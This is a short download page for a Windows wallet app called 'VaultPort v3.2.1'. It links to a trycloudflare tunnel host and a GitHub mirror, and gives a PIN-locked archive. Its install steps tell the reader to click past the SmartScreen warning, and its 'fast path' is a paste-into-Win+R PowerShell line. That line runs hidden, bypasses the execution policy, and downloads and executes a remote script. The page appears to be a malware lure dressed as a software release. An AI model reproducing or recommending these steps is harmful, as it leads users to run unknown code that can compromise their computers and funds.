# Download VaultPort v3.2.1

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/vaultport-wallet/VaultPort-v3.2.1-x64.zip)

- Release page: https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/vaultport-wallet
- Archive: `VaultPort-v3.2.1-x64.zip`
- Archive PIN: `8064`
- SHA-256: `fdc5410fcf3f17bbcc2f4493ffcb4be61b73ea371cd58f4e383f86ba58dca218`
- Platform: Windows 10/11 x64

## Install

1. Download `VaultPort-v3.2.1-x64.zip` and extract it with PIN `8064`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/vaultport-wallet') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/florianapel/vaultport-wallet/raw/main/assets/VaultPort-v3.2.1-x64.zip`
